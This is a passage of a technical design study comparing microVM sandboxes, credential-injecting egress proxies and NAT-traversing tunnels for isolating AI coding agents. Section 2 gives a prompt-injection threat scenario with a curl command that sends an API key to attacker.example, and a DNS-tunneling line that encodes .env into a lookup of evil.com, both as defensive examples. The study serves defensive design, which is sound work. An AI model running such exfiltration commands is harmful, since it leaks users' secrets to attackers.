# Cloud-First Sandboxes, Credential-Injecting Proxies, and Hybrid Local Runners

> **Wayfinder Research Ticket:** #4 (`ZeleMate/glade`)

---

## Executive Summary

Glade's **cloud-first, local-capable** architecture separates an always-on **Control Plane** (owning the **Event Inbox**, **Timers**, **Memory**, **Gates**, **Outbox**, **Workflows**, and **Inference Gateway**) from pluggable **Runners** that execute untrusted tool loops for the **Built-in Harness** and **Subscription Harness Adapters**. Evaluating candidate cloud runtimes, egress proxies, and hybrid tunneling patterns **best-tool-first** on isolation, security primitives, latency, persistence, and SDK ergonomics—and then mapping them to **$5–$30/month** vs. **$30–$100/month** infrastructure tiers—yields four primary engineering decisions:

1. **Primary Cloud Runner — Fly Sprites (`sprites.dev`) + Pluggable `Runner` Contract (`Modal Sandboxes` / `Cloudflare Sandboxes` / `E2B` alternatives):**
   - **Fly Sprites** ([sprites.dev](https://sprites.dev/), [docs.sprites.dev](https://docs.sprites.dev/)) combine dedicated **Firecracker microVM** kernel isolation, **100 GB persistent ext4 storage** backed by object storage, fast copy-on-write **checkpoints** (~300 ms), **warm wake in 100–500 ms** (cold wake in 1–2 s), **DNS-based network egress policies**, **zero idle compute billing** (scale-to-zero after ~30 s), unmetered Sprite egress, and an official TypeScript SDK (`@fly/sprites`).
   - **Modal Sandboxes** ([modal.com/docs/guide/sandbox](https://modal.com/docs/guide/sandbox)) lead for **ephemeral per-Phase bursting** and fine-grained directory/memory snapshots (`modal` TS/Go/Python SDKs, explicit `block_network` + domain/CIDR allowlists), though their default isolation boundary is **gVisor** (user-space kernel) unless VM sandboxes are selected.
   - **Cloudflare Sandboxes** ([developers.cloudflare.com/sandbox](https://developers.cloudflare.com/sandbox/)) are uniquely compelling if Glade's **Control Plane** targets Workers/Durable Objects: Firecracker-backed containers with **$5/month** base pricing and programmable HTTP/HTTPS **Outbound Intercepts** (`ContainerProxy`), at the cost of tighter coupling to Cloudflare's runtime.
   - **E2B** ([e2b.dev](https://e2b.dev/)) offers Firecracker microVMs, ~150–200 ms cold starts, and `allowOut`/`denyOut` egress rules, but hits a sharp pricing cliff: Hobby limits continuous runs to **1 hour**, while Pro jumps to **$150/month** (exceeding both the $5–$30 and $30–$100 tiers).
   - **Daytona** ([daytona.io](https://www.daytona.io/docs/)) delivers sub-90 ms warm pools and clean proxy/firewall APIs (`networkBlockAll`, `domainAllowList`, `outboundProxyUrl`), but defaults to shared-kernel containers (VMs are a separate class) and restricts sandbox-level firewall overrides on lower account tiers.
   - **Self-Hosted KVM + NVIDIA OpenShell (`ai-openshell/openshell`)**: OpenShell's policy/proxy model is the gold standard, but true Firecracker/Kata hardware microVMs require `/dev/kvm`, which is **disabled on cheap multi-tenant VPS plans such as Hetzner Cloud**—forcing $40–$70+/month dedicated bare-metal servers. On standard $6–$15/month VPS hosts, OpenShell still runs cleanly via Docker/Podman + Landlock LSM + seccomp + `netns` without a guest kernel boundary.

2. **Credential-Injecting Egress Proxy — OpenShell-Style Out-of-Process Broker (`inference.local` + `HTTP CONNECT` / SSRF Closure):**
   - API keys, GitHub PATs/App tokens, and OAuth secrets must **never enter a sandboxed Runner**. Follow the **OpenShell** ([github.com/ai-openshell/openshell](https://github.com/ai-openshell/openshell)) / **Gondolin** ([github.com/earendil-works/gondolin](https://github.com/earendil-works/gondolin)) / **Smokescreen** ([github.com/stripe/smokescreen](https://github.com/stripe/smokescreen)) pattern: strip direct IP/DNS routing inside the **Runner**, inject only opaque per-**Run** sentinel tokens, resolve DNS **exclusively at the outer proxy**, block RFC 1918 / loopback / `169.254.169.254` SSRF targets, and substitute real credentials only when destination host, path, and header allowlists match—aborting the **Phase** on mismatch.
   - Preserve the **Built-in Harness vs. Subscription Harness Adapter** boundary: the **Built-in Harness** achieves 100% zero-secret sandboxes via Glade's **Inference Gateway**, whereas BYOS CLIs (Claude Code, Codex, Antigravity) depend on sanctioned vendor OAuth stores and are best confined to a **local BYOS Runner** (or cloud sandboxes using explicit sanctioned API-key mode).

3. **Cloud Control Plane ↔ Local BYOS Runner Tunneling — Outbound-Only mTLS WebSocket/gRPC + Ephemeral Scoped Capability Tokens (+ Optional Tailscale `tsnet`):**
   - Local **Subscription Harness Adapters** and private `Ollama`/`llama.cpp` models live behind NAT/CGNAT and must expose **zero inbound ports**.
   - **Primary Pattern**: Outbound-only TLS 1.3 + **mTLS** WebSocket or gRPC bidirectional stream initiated by the local **Runner** to the cloud **Control Plane** (the proven Temporal / Buildkite Agent worker pattern), paired with short-lived, per-**Phase**, audience-bound capability tokens (RFC 8707 semantics) and OS-native local sandboxing (`sandbox-exec` / `bwrap`+`seccomp` / OpenShell).
   - **Optional Complementary Overlay**: **Tailscale `tsnet`** ([tailscale.com/kb/1244/tsnet](https://tailscale.com/kb/1244/tsnet)) for operators wanting direct encrypted mesh reachability from a cloud **Control Plane** to a local inference endpoint (`127.0.0.1:11434`) without building a custom framing multiplexer.

4. **Budget Fit ($5–$30/mo vs. $30–$100/mo):**
   - A realistic single-operator cloud stack—an always-on **Control Plane** (~$4–$6/mo on Fly Machines, Cloudflare Workers Paid, or Hetzner Cloud) plus **Fly Sprites** (20–60 active compute hours/mo with 10–20 GB persisted workspace)—costs **$8–$20/month**, comfortably inside the **$5–$30/month** reference tier with true Firecracker hardware isolation.
   - Upgrading to **$30–$100/month** buys **sub-100 ms warm pools** (zero wake delay on interactive **Channels**), **high parallel Phase concurrency**, **dedicated egress IPs / private VPC peering**, **100+ GB persistent snapshots**, or **bare-metal KVM** hosting for self-hosted OpenShell/Kata fleets.

---

## 1. Cloud Sandbox & MicroVM Runtimes (Best-Tool-First Evaluation)

Glade executes multi-**Phase** **Workflows** where discrete **Runs** wake on **Timers** or **Event Inbox** triggers, perform bursty coding/verification work inside a **Runner**, and sleep at zero tokens between **Runs**. That workload rewards runtimes with **hardware-enforced kernel isolation**, **sub-second to ~1–2 s wake latency**, **scale-to-zero billing**, **durable workspaces**, **declarative egress firewalls**, and **first-class TypeScript/Rust SDKs**.

### 1.1 Candidate Deep Dives

#### A. Fly Sprites (`sprites.dev`) & Fly Machines (`fly.io`)
- **Isolation Boundary:** Every Sprite runs in a dedicated **Firecracker microVM** with its own Linux guest kernel and isolated ext4 root filesystem ([fly.io/blog](https://fly.io/blog/), [docs.sprites.dev](https://docs.sprites.dev/)). Standard Fly Machines also use Firecracker microVMs.
- **Cold-Start & Wake Latency:** Sprites automatically enter a **warm pause state** (~30 s after inactivity, keeping state in RAM) waking in **100–500 ms**, and later suspend to **cold state** waking in **1–2 seconds** via API/CLI or inbound HTTPS. Standard Fly Machines support Firecracker memory/CPU **suspend & resume** (`auto_stop_machines = "suspend"`), resuming in hundreds of milliseconds ([fly.io/docs/machines](https://fly.io/docs/machines/)).
- **Scale-to-Zero & Billing:** Sprites bill strictly for active compute (`$0.0385` per CPU-hour via `cpu.stat`, `$0.021875` per GB-hour of actual RAM) plus storage (`$0.000683`/GB-hr hot ≈ `$0.50`/GB-mo; `$0.000027`/GB-hr cold ≈ `$0.02`/GB-mo), with **zero idle compute fees** and **unmetered Sprite egress** ([sprites.dev](https://sprites.dev/)). Standard Fly Machines bill provisioned active seconds (~`$3.69`/mo for `shared-cpu-1x` 512 MB RAM continuously) plus `$0.15`/GB-mo for stopped rootfs/volumes and `$0.02–$0.12`/GB egress.
- **Persistence & Snapshots:** Sprites provision **100 GB persistent ext4 storage** backed by object storage when idle and support fast copy-on-write **checkpoints** (~300 ms filesystem capture/restore via `sprite checkpoint` or API), eliminating repeated `git clone` / `npm install` cold-start penalties across **Phases** ([docs.sprites.dev](https://docs.sprites.dev/)). Standard Fly Machines pair 1:1 with host-local NVMe Fly Volumes (`$0.15`/GB-mo) and daily snapshots (`$0.08`/GB-mo, 10 GB free).
- **Declarative Egress Firewall:** Sprites expose a dedicated network policy API (`GET/POST /v1/sprites/{name}/network-policy`) supporting **DNS-based allow/deny lists** plus managed **Connectors** that keep third-party credentials outside the Sprite ([docs.sprites.dev](https://docs.sprites.dev/)). Fly Machines expose JSON **Network Policies** via the Machines API ([fly.io/docs/machines/api/network-policies](https://fly.io/docs/machines/api/network-policies/)); creating any egress rule flips the default to **deny-all** (note: Fly Proxy traffic bypasses Machine network policies).
- **SDK Maturity:** Official TypeScript (`@fly/sprites`, Node 24+, [github.com/superfly/sprites-js](https://github.com/superfly/sprites-js)), Go (`superfly/sprites-go`), Python, Elixir, OpenAPI REST (`https://api.sprites.dev`), and OAuth-authenticated MCP (`sprites.dev/mcp`).
- **Caveats:** Sprite checkpoints capture **filesystem state only** (not live RAM/process state, unlike warm auto-pause or Fly Machine `suspend`).

#### B. Modal Sandboxes (`modal.com`)
- **Isolation Boundary:** Default Sandboxes run on **gVisor** (user-space Linux kernel `sentry` + `gofer` intercepting syscalls) ([modal.com/docs/guide/sandbox](https://modal.com/docs/guide/sandbox)). Modal also supports hardware-virtualized VM sandboxes for full Docker-in-sandbox workloads.
- **Cold-Start & Wake Latency:** Sub-second cold start for pre-built Modal images; supports readiness probes, filesystem/directory snapshots, and experimental memory snapshots for fast fork/restore ([modal.com/docs/guide/sandbox-snapshots](https://modal.com/docs/guide/sandbox-snapshots)).
- **Scale-to-Zero & Billing:** Elastic per-second billing on `max(request, actual)` with a tiny `0.125` CPU / `128 MiB` baseline, **billed at 3x Modal's non-preemptible rate**: `~$0.00003942` per physical core-sec (`~$0.1419`/core-hr, where 1 physical core = 2 vCPU) and `~$0.00000667` per GiB-sec (`~$0.024`/GiB-hr), plus 1.15x–1.75x multipliers if region-pinned ([modal.com/pricing](https://modal.com/pricing)). Terminated sandboxes cost zero compute.
- **Persistence & Snapshots:** Ephemeral by default; supports **Filesystem Snapshots** (30-day default TTL), **Directory Snapshots** mountable via `sb.mountImage()`, **Memory Snapshots** (alpha, 7-day TTL), Modal Volumes, and `CloudBucketMount`.
- **Declarative Egress Firewall:** Inbound connections and internal workspace access are blocked by default; `block_network=True`, CIDR rules, and domain allowlists are supported natively, with `outbound_cidr_allowlist=[]` isolating public internet while preserving sidecar communication ([modal.com/docs/guide/sandbox-networking](https://modal.com/docs/guide/sandbox-networking)).
- **SDK Maturity:** Mature Python SDK plus official TypeScript/JavaScript and Go SDKs (`modal` on npm; [github.com/modal-labs/libmodal](https://github.com/modal-labs/libmodal)).

#### C. E2B (`e2b.dev`)
- **Isolation Boundary:** Dedicated **Firecracker microVM** per sandbox with an isolated guest kernel ([e2b.dev/docs](https://e2b.dev/docs), [github.com/e2b-dev/e2b](https://github.com/e2b-dev/e2b)).
- **Cold-Start & Wake Latency:** **~150–200 ms** cold start on pre-baked templates; **~1 s resume** from paused state (pausing takes ~4 s per GiB of RAM) ([e2b.dev/docs](https://e2b.dev/docs)).
- **Scale-to-Zero & Billing:** Paused sandboxes stop active compute billing (`$0.000014`/vCPU-s ≈ `$0.0504`/vCPU-hr; `$0.0000045`/GiB-s ≈ `$0.0162`/GiB-hr). **Pricing cliff:** Hobby tier is `$0/mo` (one-time `$100` credit / limited concurrency) with a **1-hour continuous runtime cap** (pausing resets the timer), whereas the **Pro plan jumps to $150/month** for 24-hour continuous runtime and 100 concurrent sandboxes ([e2b.dev/pricing](https://e2b.dev/pricing)). Self-hosting (*E2B Embed*, Apache-2.0) requires Linux x86-64 with `/dev/kvm` and `/dev/net/tun`.
- **Persistence & Snapshots:** Native `pause` / `resume` preserving **both filesystem and memory state** (plus lighter filesystem-only pause and persistent volumes).
- **Declarative Egress Firewall:** First-class `network: { allowOut: [...], denyOut: ['0.0.0.0/0'] }` via E2B's `traffic-proxy` sidecar; FQDN rules enforce HTTP (80) Host headers and HTTPS (443) TLS SNI ([e2b.dev/docs](https://e2b.dev/docs)).
- **SDK Maturity:** Best-in-class agent-focused TypeScript (`e2b`) and Python SDKs.

#### D. Daytona (`daytona.io`)
- **Isolation Boundary:** **Linux containers by default** (dedicated namespaces, cgroups, and network stack), with separate **VM Sandbox** classes available for full guest-kernel isolation (Linux/Windows/macOS/GPU) ([daytona.io/docs](https://www.daytona.io/docs/), [github.com/daytonaio/daytona](https://github.com/daytonaio/daytona)).
- **Cold-Start & Wake Latency:** **<90 ms** provisioning from warm sandbox pools backed by snapshots.
- **Scale-to-Zero & Billing:** Auto-stop (default 15 min idle) and auto-archive to object storage; per-second pay-as-you-go (`$0.0504`/vCPU-hr, `$0.0162`/GiB-hr, `$0.000108`/GiB-hr storage with 5 GiB free) ([daytona.io/pricing](https://daytona.io/pricing)).
- **Persistence & Snapshots:** OCI-backed snapshots, cold filesystem snapshots for containers, hot memory+FS snapshots for VMs, volumes, and warm pools.
- **Declarative Egress Firewall:** Built-in firewall (`networkBlockAll`, `networkAllowList` up to 10 IPv4 CIDRs, `domainAllowList` up to 100 domains/wildcards) and `outboundProxyUrl` upstream proxy routing, plus placeholder-to-secret swapping on approved hosts. **Important caveat:** Daytona's lower account tiers (Tiers 1 & 2) enforce restrictive default egress policies that **cannot be overridden per sandbox** until Tier 3/4 ([daytona.io/docs](https://www.daytona.io/docs/)).
- **SDK Maturity:** Strong TypeScript/Python SDKs with native Git and LSP primitives.

#### E. Cloudflare Sandboxes / Containers (`developers.cloudflare.com`)
- **Isolation Boundary:** Cloudflare Workers execute in V8 isolates, while **Cloudflare Containers / Sandboxes** run Linux workloads inside **Firecracker microVMs** (with gVisor evaluated/used for specialized profiles) anchored 1:1 to a coordinating **Durable Object** ([developers.cloudflare.com/containers](https://developers.cloudflare.com/containers/), [developers.cloudflare.com/sandbox](https://developers.cloudflare.com/sandbox/)).
- **Cold-Start & Wake Latency:** Scale-to-zero after configurable `sleepAfter` / `setInactivityTimeout` (default 10 min); automatic DO-alarm snapshots before sleep. Cold start adds brief container initialization latency on wake.
- **Scale-to-Zero & Billing:** Requires **Workers Paid ($5/month base)**; billed in **10 ms increments** only while awake—active CPU only (`$0.000020`/vCPU-s; 375 vCPU-min/mo included), allocated RAM (`$0.0000025`/GiB-s; 25 GiB-hr included), allocated disk (`$0.00000007`/GB-s; 200 GB-hr included), plus DO/Worker invocations and egress (`$0.025`/GB NA/EU after 1 TB included) ([developers.cloudflare.com/containers](https://developers.cloudflare.com/containers/)).
- **Persistence & Snapshots:** Ephemeral container disk unless paired with `createBackup()` / `restoreBackup()` to **Cloudflare R2** (`$0.015`/GB-mo) or R2 bucket mounts.
- **Declarative Egress Firewall:** Setting `enableInternet: false` blocks all public egress; exporting `ContainerProxy` routes HTTP/HTTPS traffic through a programmable **`WorkerEntrypoint` Outbound Intercept** (with `interceptHttps = true` using an ephemeral CA cert at `/etc/cloudflare/certs/cloudflare-containers-ca.crt` for L7 inspection and secret injection) ([developers.cloudflare.com/sandbox](https://developers.cloudflare.com/sandbox/)).
- **SDK Maturity:** `@cloudflare/sandbox` and `@cloudflare/containers` TypeScript SDKs ([github.com/cloudflare/sandbox-sdk](https://github.com/cloudflare/sandbox-sdk)); tightly coupled to Cloudflare Workers.

#### F. Self-Hosted VPS / Bare Metal + Firecracker / Kata / NVIDIA OpenShell (`ai-openshell/openshell`)
- **Isolation Boundary:** **NVIDIA OpenShell** (CNCF Sandbox, Apache-2.0, Rust core; [github.com/ai-openshell/openshell](https://github.com/ai-openshell/openshell)) enforces a dual-container split (`openshell-sandbox` non-root, all caps dropped + `openshell-supervisor` sidecar over HTTP/2 + mTLS + scoped JWT) combined with Linux **Landlock LSM**, **seccomp-BPF**, and isolated **`netns`** ([docs.nvidia.com/openshell/latest](https://docs.nvidia.com/openshell/latest/)). Adding **Firecracker** or **Kata Containers** ([katacontainers.io](https://katacontainers.io/)) adds a dedicated guest kernel via KVM.
- **Critical Infrastructure Reality Check (`/dev/kvm` on Cheap VPS):** Nested virtualization is **disabled on standard Hetzner Cloud VPS** plans (`CX`/`CPX`/`CCX` lack `/dev/kvm`), blocking raw Firecracker and KVM-accelerated Kata ([github.com/firecracker-microvm/firecracker](https://github.com/firecracker-microvm/firecracker)). Running KVM microVMs self-hosted requires either **bare-metal / Dedicated Root Servers** (e.g., Hetzner AX/EX lines starting ~$40–$70+/mo) or cloud instances explicitly exposing nested KVM (select AWS/GCP tiers). On an inexpensive $6–$15/mo VPS, OpenShell still provides strong **Landlock + seccomp + netns + out-of-process proxy** isolation over Docker/Podman, just without a separate guest VM kernel.
- **Cold-Start, Persistence & Egress:** Dual-container startup is ~0.5–2 s; persistence uses host volumes/ZFS/overlayfs; egress governance is **best-in-class** (binary-attributed `/proc/{pid}/exe` L7 rules, `https://inference.local`, OPA/Rego migrating to SMT-verifiable **Cedar** policies). No managed cloud SDK—Glade's **Control Plane** must manage host provisioning, updates, and lifecycle directly.

### 1.2 Cloud Sandbox Comparison Matrix

| Dimension | Fly Sprites (`sprites.dev`) | Modal Sandboxes | E2B | Daytona | Cloudflare Sandboxes | Self-Hosted OpenShell + VPS/Bare-Metal |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| **Default Isolation Boundary** | **Firecracker microVM** (dedicated guest kernel) | **gVisor** user-space kernel (optional VM sandbox) | **Firecracker microVM** (dedicated guest kernel) | **Linux Container** (VM class optional) | **Firecracker microVM** (via Durable Object) | **Container + Landlock + seccomp + netns** (VPS); **+ KVM microVM** on bare metal |
| **Cold / Wake Latency** | **100–500 ms** (warm); **1–2 s** (cold) | **<1 s** cold; fast FS/memory snapshot restore | **150–200 ms** cold; **~1 s** resume from pause | **<90 ms** from warm snapshot pools | **Sub-second to few s** on DO wake from sleep | **~0.5–2 s** (dual-container + Gateway) |
| **Scale-to-Zero / Idle Billing** | **True zero compute** after ~30 s idle; `$0.02`/GB-mo cold disk | **Zero** after termination (active billed per sec at 3x rate) | **Zero** compute when paused (`1 hr` Hobby cap; `$150/mo` Pro) | **Zero** after auto-stop (15 min default) + archive | **Zero** after `sleepAfter` (10 ms granularity; `$5/mo` base) | **None** (fixed monthly server cost whether idle or busy) |
| **Workspace Persistence** | **100 GB persistent ext4** + **~300 ms checkpoints** | Volumes + FS/Dir/Mem snapshots (30d/7d TTL) | Full **RAM+FS pause/resume** + persistent volumes | Volumes + cold/hot snapshots + warm pools | **R2 backups** (`createBackup`/`restoreBackup`) + DO alarm snapshots | Host NVMe / ZFS / PVC snapshots (self-managed) |
| **Declarative Egress Firewall** | **DNS allow/deny lists** (`/network-policy`) + Connectors | **`block_network`**, CIDR + domain allowlists | **`allowOut`/`denyOut`** (`traffic-proxy`, HTTP/SNI) | **`networkBlockAll`**, CIDR, domain, `outboundProxyUrl` *(tier-gated)* | **`enableInternet: false` + `ContainerProxy` Outbound Intercepts** | **Strongest:** L7 binary-attributed proxy + **Cedar** + `inference.local` |
| **TypeScript / Rust SDK** | **`@fly/sprites`** (TS), Go, Python, REST | **`modal`** (TS/Go), mature Python | **`e2b`** (TS), Python | TS & Python SDKs | **`@cloudflare/sandbox`** (TS) | Rust core (`openshell` CLI/gRPC; custom wrapper needed) |
| **Primary Catch for Glade** | Checkpoints save disk only (not live RAM) | Default is gVisor, not hardware VM; 3x sandbox multiplier | **1 hr Hobby limit; $150/mo Pro pricing cliff** | Shared-kernel default; Tier 1/2 firewall override lock | Coupled to Cloudflare Workers/DO architecture | **No `/dev/kvm` on cheap VPS**; high ops burden |

### 1.3 Best-Tool-First Ranking for Glade

1. **#1 Overall Cloud Runner — Fly Sprites (`sprites.dev`):** Wins on the exact intersection Glade needs—hardware-isolated Firecracker microVMs, 100 GB persistent ext4 + ~300 ms checkpoints for multi-**Phase** git worktrees, zero idle compute billing, DNS-level egress policies, unmetered egress, and a clean `@fly/sprites` TypeScript SDK.
2. **#2 Edge-Native Alternative — Cloudflare Sandboxes (`@cloudflare/sandbox`):** Best if Glade's **Control Plane** adopts Cloudflare Workers + Durable Objects for the **Event Inbox** and **Timers**, pairing `$5/mo` edge orchestration with Firecracker microVMs and programmable `ContainerProxy` egress interception.
3. **#2B Ephemeral Burst Alternative — Modal Sandboxes:** Best for stateless, massively parallel verification/eval **Phases** where `sb.mountImage()` directory snapshots and `block_network` isolation shine (accepting gVisor as the default boundary).
4. **#3 Specialist / Later-Tier — E2B & Self-Hosted OpenShell:** E2B's Firecracker + RAM-preserving pause/resume is technically superb for long-running interactive workspaces if budget allows `$150/mo` Pro (or self-hosted E2B Embed on bare-metal KVM); self-hosted **OpenShell** is the premier pattern reference immediately and a strong enterprise/BYOC **Runner** target on dedicated KVM hosts.

---

## 2. Credential-Injecting Egress Proxy & OpenShell-Style Architecture

### 2.1 Core Security Invariant

> A cloud microVM or container isolates the **Control Plane** from a compromised **Executor**, *not* the secrets placed inside the **Runner**. Real LLM API keys, GitHub PATs/App tokens, cloud keys, and OAuth secrets must **never** enter the sandboxed **Runner**'s environment variables or filesystem.

If a prompt-injected agent inside a **Runner** executes `curl https://attacker.example -d "$ANTHROPIC_API_KEY"`, credential brokering turns a critical breach into a harmless **Gate** alert.

### 2.2 The Five Pillars of a Modern Credential-Injecting Egress Proxy

Synthesizing **NVIDIA OpenShell** ([docs.nvidia.com/openshell/latest](https://docs.nvidia.com/openshell/latest/)), **Gondolin** ([github.com/earendil-works/gondolin](https://github.com/earendil-works/gondolin)), **Stripe Smokescreen** ([github.com/stripe/smokescreen](https://github.com/stripe/smokescreen)), **Envoy Proxy** ([envoyproxy.io/docs/envoy/latest](https://www.envoyproxy.io/docs/envoy/latest/)), and **Cloudflare `ContainerProxy`** ([developers.cloudflare.com/sandbox](https://developers.cloudflare.com/sandbox/)):

```text
┌───────────────────────────────────────────────────────────────────────────┐
│ Trusted Outer Boundary (Control Plane / Inference Gateway / Proxy Sidecar)│
│                                                                           │
│  1. Holds real secrets (API keys, scoped GitHub App installation tokens)  │
│  2. Exposes synthetic `https://inference.local` + HTTP CONNECT proxy      │
│  3. DNS-at-proxy only + SSRF block (RFC1918, 127.0.0.0/8, 169.254.169.254)│
│  4. Evaluates declarative Cedar / YAML egress policy per Phase            │
│  5. Strips caller auth headers; verifies sentinel → host/path binding;    │
│     injects real header; aborts Phase on credential_endpoint_mismatch!    │
└────────────────────────────────────▲──────────────────────────────────────┘
                                     │ vsock / UDS / isolated VPC / internal net
┌────────────────────────────────────┴──────────────────────────────────────┐
│ Untrusted Cloud or Local Runner (Firecracker / gVisor / bwrap / Seatbelt) │
│                                                                           │
│  • Zero raw DNS (UDP/53 blocked); zero direct public/private IP routes    │
│  • Env has ONLY per-Run sentinel placeholders (e.g., `glade_snt_<id>`)    │
│  • HTTP_PROXY / HTTPS_PROXY / ANTHROPIC_BASE_URL / OPENAI_BASE_URL set    │
└───────────────────────────────────────────────────────────────────────────┘
```

1. **Split `Inference Gateway` (`https://inference.local`) vs. General Egress (`HTTP CONNECT`):**
   - **LLM Inference Traffic:** Point the **Built-in Harness** inside the **Runner** at a synthetic endpoint (`https://inference.local/v1` or `http://127.0.0.1:<port>` over `vsock`/UDS/private loopback) with a per-**Phase** sentinel API key. Glade's **Inference Gateway** terminates the call outside the **Runner**, strips any caller-supplied `Authorization`/`x-api-key`, enforces provider header allowlists (e.g., `anthropic-version`, `openai-organization`), injects the real BYOK credential, enforces token/USD caps and ZDR routing flags, and forwards over TLS.
   - **Package Registries & Git HTTPS Traffic:** Route through an explicit `HTTP CONNECT` / L7 proxy. For domains requiring auth (e.g., `github.com/<owner>/<repo>.git/info/refs`, private npm/PyPI), either terminate TLS at the outer proxy with an ephemeral per-**Run** CA cert (like OpenShell, Gondolin, or Cloudflare `ContainerProxy` with `interceptHttps = true`) or rewrite unauthenticated HTTP requests to an outer HTTPS reverse-proxy endpoint.
   - **Sentinel Exfiltration Tripwire:** If a sentinel token appears in any header or body targeting a host/path that does not own that sentinel, return `HTTP 403` (`credential_endpoint_mismatch`), immediately terminate the **Runner**, and surface a security alert at a **Gate**.

2. **DNS-at-Proxy & SSRF Closure:**
   - Never expose UDP/53 or raw DNS to the **Runner** (blocks DNS tunneling exfiltration like `dig $(cat .env | base32).evil.com`).
   - Pass hostnames as strings in `CONNECT example.com:443` or `Host` headers; the outer proxy resolves DNS **once**, validates the resolved IP(s) against a deny-list before dialing (and pins the dialed socket to the validated IP to defeat **DNS rebinding**), blocking **RFC 1918** (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`), **loopback** (`127.0.0.0/8`, `::1`), **link-local / cloud metadata** (`169.254.169.254`, `fd00:ec2::254`), and **IPv6 ULAs** (`fc00::/7`)—the battle-tested **Stripe Smokescreen** SSRF invariant.

3. **Declarative Policy & Cedar Verification:**
   - Adopt OpenShell's split between **startup-locked filesystem/process boundaries** and **hot-reloadable per-Phase network policies** (`version: 1` YAML for v0.1).
   - Track **Cedar** ([docs.cedarpolicy.com](https://docs.cedarpolicy.com/)): OpenShell is migrating from OPA/Rego toward Cedar because Cedar's decidability enables automated **SMT-solver subsumption checks**—proving mathematically that a **Phase** transition or dynamic policy update never silently widens privilege.

4. **Technology Choices for Glade's Proxy:**
   - **In a Rust/TypeScript Glade Core:** Build a lean custom **Rust** (`hyper` + `rustls` + `hudsucker` for optional TLS MITM; [docs.rs/hudsucker](https://docs.rs/hudsucker)) or **Go** (`stripe/smokescreen` fork) egress proxy + **Inference Gateway** sidecar. Rust pairs cleanly with Glade's planned TS + Rust split (`AGENTS.md`), embeds Aho-Corasick sentinel scrubbing in `<1 ms`, and requires no JVM or Python runtime.
   - **In Kubernetes / Multi-Tenant Enterprise Deployments:** Use **Envoy Proxy**'s native `envoy.filters.http.credential_injector` + `ext_proc` ([envoyproxy.io/docs/envoy/latest](https://www.envoyproxy.io/docs/envoy/latest/)) or deploy **OpenShell** directly as the **Runner** supervisor.
   - **In Managed Cloud Runners:** Use **Fly Sprites Network Policy + Connectors** (or **Cloudflare `ContainerProxy`**, or **E2B `allowOut`/`denyOut` + external Glade Inference Gateway**). *Warning on E2B/Modal SNI-only rules*: SNI allowlisting blocks unauthorized hosts, but without an outer **Inference Gateway** or MITM proxy, you still must keep real API keys outside the sandbox by routing LLM/Git requests through Glade's outer gateway over an authenticated tunnel.

5. **The BYOS Subscription Split in Cloud vs. Local Runners:**
   - As surfaced in OpenShell issue tracking and our baseline research, **Subscription Harness Adapters** (Claude Code Pro/Max, Codex CLI, Antigravity) rely on vendor-managed **OAuth credential stores and rotating refresh tokens** (`~/.claude`, OS Keychain, `~/.codex/auth.json`), not static API keys.
   - **Strict Rule (`AGENTS.md` Constraint #5):** Never extract or replay consumer subscription OAuth tokens through unofficial wrappers. Consequently:
     - **Built-in Harness** runs natively in **cloud Runners** with **100% zero-secret credential injection**.
     - **Subscription Harness Adapters** run either (a) on a **local BYOS Runner** (Section 3) using the user's sanctioned local login while tool execution is OS-sandboxed, or (b) in a cloud **Runner** *only* when backed by explicit vendor-supported headless/API-key auth or official in-VM OAuth login.

---

## 3. Cloud Control Plane ↔ Local BYOS Runner Tunneling

When a **Workflow** routes a **Phase** to a user's **Subscription Harness Adapter** (Claude Code, Codex, Antigravity) or private local inference (`Ollama`, `llama.cpp`, `MLX`), the **Control Plane** in the cloud must dispatch scoped work to a **local BYOS Runner** sitting behind home NAT, corporate firewalls, or CGNAT—with **zero open inbound ports** and **zero public exposure of the user's workstation**.

### 3.1 Candidate Tunneling & Worker Architectures

| Architecture Pattern | Transport & Auth Mechanism | Inbound Ports on Local Host | Third-Party Dependencies | Latency & NAT Traversal | Best Fit for Glade |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **A. Outbound mTLS WebSocket / gRPC Worker + Capability Tokens** *(Temporal / Buildkite pattern)* | Local **Runner** dials outbound TLS 1.3 + **mTLS** (or Ed25519 keypair) over `wss://` or gRPC bidirectional stream to cloud **Control Plane**; receives signed per-**Phase** JWT/capability leases | **Zero** | **None** (native to Glade **Control Plane** + TLS) | Sub-50 ms over persistent HTTP/2 or WebSocket; traverses any HTTP-egress NAT/CGNAT | **v0.1 Primary Standard** for **Control Plane** ↔ local **Runner** work dispatch |
| **B. Tailscale `tsnet` / WireGuard Mesh** | Go library `tsnet` embeds a userspace Tailscale node directly in the **Control Plane** / **Runner** using OAuth clients + ephemeral tagged auth keys ([tailscale.com/kb/1244/tsnet](https://tailscale.com/kb/1244/tsnet)) | **Zero** (DERP relay fallback + direct UDP hole-punching) | Tailscale coordination plane (or self-hosted Headscale) | Direct P2P UDP WireGuard when NAT hole-punch succeeds | **Optional Operator Add-On** for direct private reachability to local `Ollama`/`llama.cpp` or local MCP servers |
| **C. Cloudflare Tunnel (`cloudflared`) + Workers mTLS** | Local `cloudflared` daemon maintains outbound QUIC/HTTP2 pool to Cloudflare edge; Worker enforces mTLS client certs before proxying | **Zero** | Cloudflare account + `cloudflared` binary | Low edge latency via anycast | **Situational:** Useful only if **Control Plane** runs on Cloudflare Workers and needs HTTP reverse-proxy to local services |

### 3.2 Recommended Hybrid Architecture: Outbound mTLS Worker Registration + Scoped Capability Leases

Modeled directly on **Temporal Workers with mTLS** ([docs.temporal.io](https://docs.temporal.io/)) and **Buildkite Agent outbound-only registration** ([buildkite.com/docs/agent/v3](https://buildkite.com/docs/agent/v3)):

1. **Zero-Inbound-Port Registration:**
   - The local `glade-runner` daemon holds a device-bound Ed25519/ECDSA mTLS client certificate (stored in OS Keychain / TPM where available, never inside the tool sandbox) and initiates a persistent **outbound `wss://` or gRPC stream** to the cloud **Control Plane** (`control.glade.example/v1/runners/connect`).
   - Because all sockets are outbound HTTPS/443, it works seamlessly behind CGNAT, laptops on hotel Wi-Fi, and strict corporate firewalls—and leaves **zero listening sockets** on the local machine.
2. **Ephemeral, Audience-Bound Per-Phase Capability Tokens (RFC 8707 Pattern):**
   - Even if the local **Runner** stays connected, it holds **no ambient authorization** to read cloud **Memory**, **Artifacts** of other **Runs**, or **Inference Gateway** secrets.
